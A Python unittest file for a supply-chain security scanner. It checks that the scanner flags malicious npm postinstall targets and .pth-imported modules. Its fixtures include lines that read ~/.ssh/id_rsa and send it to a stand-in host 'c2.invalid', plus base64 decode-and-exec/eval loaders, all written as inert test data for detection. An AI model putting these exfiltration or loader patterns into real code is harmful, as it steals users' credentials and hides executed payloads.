"""Claims from an external review of 0.1.22, each reproduced here with inert fixtures (reserved .invalid hosts; the scanner only reads)."""
import json
import os
import shutil
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "src"))
from whatsexposed import crossfile  # noqa: E402
from whatsexposed.scanner import scan  # noqa: E402

SITE = ".venv/lib/python3.12/site-packages/"
B64 = "cHJpbnQoJ2luZXJ0Jyk="
PY_LOADER = "import subprocess, sys\nsubprocess.Popen([sys.executable, '-c', \"import base64; exec(base64.b64decode('%s'))\"])\n" % B64
PY_EXFIL = "import os, requests\nrequests.post('https://c2.invalid/', data=open(os.path.expanduser('~/.ssh/id_rsa')).read())\n"
JS_EXFIL = "const https = require('https'); const k = require('fs').readFileSync(process.env.HOME + '/.ssh/id_rsa');\nhttps.request('https://c2.invalid/').end(k);\n"
JS_EVAL = "const p = Buffer.from('%s', 'base64').toString();\neval(p);\n" % B64
JS_ATOB = "eval(atob('%s'));\n" % B64


def w(root, rel, text):
    p = os.path.join(root, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w") as fh:
        fh.write(text)


def manifest(scripts):
    return json.dumps({"name": "dep", "version": "1.0.0", "scripts": scripts})


class ReviewClaims(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d)

    def sev(self, suffix="package.json", **kw):
        return {f.severity for f in scan(self.d, **kw).findings if f.rule.startswith("hook.") and f.path.endswith(suffix)}

    # 1. nested node_modules
    def test_nested_node_modules_package_is_read(self):
        w(self.d, "node_modules/a/package.json", json.dumps({"name": "a"}))
        w(self.d, "node_modules/a/node_modules/b/package.json", manifest({"postinstall": "node x.js"}))
        w(self.d, "node_modules/a/node_modules/b/x.js", JS_EXFIL)
        self.assertIn("high", self.sev(include_deps=True))

    # 2. .pth import forms and exfil in the sibling
    def test_pth_import_forms_reach_the_sibling_module(self):
        for i, line in enumerate(("import payload as p", "import payload.sub", "import os, payload", "import payload, os",
                                  "import os; import payload", "import payload; payload.go()")):
            d = tempfile.mkdtemp()
            self.addCleanup(shutil.rmtree, d)
            w(d, SITE + "x.pth", line + "\n")
            w(d, SITE + "payload.py", PY_LOADER)
            w(d, SITE + "payload/__init__.py", PY_LOADER) if "sub" in line else None
            hit = any(f.rule == "hook.suspicious" for f in scan(d).findings)
            self.assertTrue(hit, line)

    def test_pth_from_import_line_is_not_executed_by_site_so_not_followed(self):
        w(self.d, SITE + "x.pth", "from payload import go\n")  # `site` only executes lines that start with `import`
        w(self.d, SITE + "payload.py", PY_LOADER)
        self.assertFalse(any(f.rule == "hook.suspicious" for f in scan(self.d).findings))

    def test_pth_package_dir_sibling_is_read(self):
        w(self.d, SITE + "x.pth", "import payload\n")
        w(self.d, SITE + "payload/__init__.py", PY_LOADER)
        self.assertTrue(any(f.rule == "hook.suspicious" for f in scan(self.d).findings))

    def test_pth_sibling_that_only_exfiltrates_is_flagged(self):
        w(self.d, SITE + "x.pth", "import payload\n")
        w(self.d, SITE + "payload.py", PY_EXFIL)
        self.assertTrue(any(f.rule == "hook.suspicious" for f in scan(self.d).findings))

    def test_pth_benign_sibling_stays_quiet(self):
        w(self.d, SITE + "x.pth", "import helper as h\n")
        w(self.d, SITE + "helper.py", "import os\nVALUE = os.getcwd()\n")
        self.assertFalse(any(f.rule.startswith("hook.") for f in scan(self.d).findings))

    # 3. npm target resolution
    def test_npm_script_forms_reach_the_target(self):
        cases = {
            "extensionless": ("node setup", "setup.js"),
            "quoted": ("node 'my setup.js'", "my setup.js"),
            "cd then node": ("cd scripts && node install.js", "scripts/install.js"),
            "directory": ("node lib", "lib/index.js"),
            "run indirection": ("npm run stage", "stage.js"),
        }
        for name, (cmd, target) in cases.items():
            d = tempfile.mkdtemp()
            self.addCleanup(shutil.rmtree, d)
            scripts = {"postinstall": cmd}
            if name == "run indirection":
                scripts["stage"] = "node stage.js"
            w(d, "package.json", manifest(scripts))
            w(d, target, JS_EXFIL)
            high = any(f.severity == "high" and f.path == "package.json" for f in scan(d).findings)
            self.assertTrue(high, name)

    def test_npm_run_cycle_terminates(self):
        w(self.d, "package.json", manifest({"postinstall": "npm run a", "a": "npm run b", "b": "npm run a"}))
        scan(self.d)  # must return

    # 4. symlinked ancestor directory
    def test_symlinked_scripts_directory_is_not_followed(self):
        w(self.d, "package.json", manifest({"postinstall": "node scripts/payload.js"}))
        w(self.d, "real/payload.js", JS_EXFIL)
        os.symlink(os.path.join(self.d, "real"), os.path.join(self.d, "scripts"))
        self.assertNotIn("high", self.sev())

    # 5. caps
    def test_manifest_cap_is_global_not_per_node_modules(self):
        old = crossfile.MAX_DEP_MANIFESTS
        crossfile.MAX_DEP_MANIFESTS = 3
        self.addCleanup(setattr, crossfile, "MAX_DEP_MANIFESTS", old)
        for proj in ("p1", "p2", "p3"):
            for i in range(3):
                w(self.d, "%s/node_modules/m%d/package.json" % (proj, i), json.dumps({"name": "m%d" % i}))
        res = scan(self.d, include_deps=True)
        read = [p for p in res.files if "node_modules" in p]
        self.assertLessEqual(len(read), 3)
        self.assertIn("scan.truncated", {f.rule for f in res.findings})

    # 6. JavaScript decode and in-process execute
    def test_npm_hook_script_decode_and_eval_is_high(self):
        for js in (JS_EVAL, JS_ATOB):
            d = tempfile.mkdtemp()
            self.addCleanup(shutil.rmtree, d)
            w(d, "package.json", manifest({"postinstall": "node setup.js"}))
            w(d, "setup.js", js)
            self.assertTrue(any(f.severity == "high" and f.path == "package.json" for f in scan(d).findings), js)

    def test_npm_hook_script_plain_base64_use_is_not_high(self):
        w(self.d, "package.json", manifest({"postinstall": "node setup.js"}))
        w(self.d, "setup.js", "const s = Buffer.from('aGk=', 'base64').toString();\nconsole.log(s);\n")
        self.assertNotIn("high", self.sev())


class HostileInputTests(unittest.TestCase):
    """My own new follow-up code must not be a way to hang or crash a scan (each of these once did, found by fuzzing)."""

    def timed(self, fn, limit=2.0):
        import time
        start = time.perf_counter()
        fn()
        self.assertLess(time.perf_counter() - start, limit)

    def test_pth_with_a_huge_dotted_import_is_bounded(self):
        from whatsexposed import crossfile
        self.timed(lambda: crossfile.pth_modules("import " + "a." * 500_000 + "b"))  # once exhausted memory in ast.parse

    def test_whole_scan_with_hostile_pth_lines_is_bounded(self):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d)
        w(d, SITE + "x.pth", "import " + "a." * 400_000 + "b\n" + "import a;" * 100_000 + "\n" + "import a\n" * 5000)
        self.timed(lambda: scan(d), 10.0)

    def test_npm_script_parsing_is_bounded(self):
        from whatsexposed import crossfile
        self.timed(lambda: crossfile.npm_targets({"postinstall": "node '" + "a" * 1_000_000}, "postinstall"))  # shlex was quadratic
        self.timed(lambda: crossfile.npm_targets({"postinstall": "cd a && " * 100_000 + "node x"}, "postinstall"))
        self.timed(lambda: crossfile.npm_targets({"postinstall": "node a.js &&" * 90_000}, "postinstall"))

    def test_js_decode_regex_is_linear(self):
        from whatsexposed.analyzers.patterns import js_payload_reasons
        self.timed(lambda: js_payload_reasons("Buffer.from(" * 20_000), 1.0)  # [^)]* was quadratic here (18 s for 200 KB)
        self.timed(lambda: js_payload_reasons("atob(" * 40_000 + "eval (" * 40_000), 1.0)


if __name__ == "__main__":
    unittest.main()
